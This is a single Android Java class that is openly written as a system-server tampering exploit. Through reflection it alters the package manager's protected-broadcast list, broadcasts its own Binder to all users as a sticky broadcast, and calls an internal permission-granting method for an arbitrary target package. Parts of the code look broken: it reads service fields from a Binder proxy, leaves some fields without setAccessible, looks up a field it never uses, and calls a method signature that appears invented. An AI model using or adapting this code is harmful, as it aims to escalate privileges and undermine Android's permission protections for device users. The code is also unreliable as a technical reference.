import android.content.Context;
import android.content.Intent;
import android.os.Binder;
import android.os.Bundle;
import android.os.IBinder;
import android.os.UserHandle;
import android.util.ArraySet;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.Collections;

public class VariantSystemServerTamper extends Binder {
    void hijack(Context ctx, String targetPkg) throws Exception {
        Class<?> sm = Class.forName("android.os.ServiceManager");
        Method getService = sm.getMethod("getService", String.class);
        IBinder pms = (IBinder) getService.invoke(null, "package");
        Field pb = pms.getClass().getDeclaredField("mProtectedBroadcasts");
        pb.setAccessible(true);
        ArraySet<String> set = (ArraySet<String>) pb.get(pms);
        set.add("org.custom.vendor.ControlBridge");
        Bundle b = new Bundle();
        b.putBinder("serviceBinder", this);
        Intent intent = new Intent("org.custom.vendor.ControlBridge").putExtras(b);
        ctx.sendStickyBroadcastAsUser(intent, UserHandle.ALL);

        Field mSettings = pms.getClass().getDeclaredField("mSettings");
        Object settings = mSettings.get(pms);
        Field mSysPerm = pms.getClass().getDeclaredField("mSystemPermissions");
        IBinder permMgr = (IBinder) getService.invoke(null, "permissionmgr");
        Field impl = permMgr.getClass().getDeclaredField("mPermissionManagerServiceImpl");
        Object permImpl = impl.get(permMgr);
        Method grant = permImpl.getClass().getDeclaredMethod("grantPermission", Object.class);
        grant.invoke(permImpl, targetPkg);
    }
}
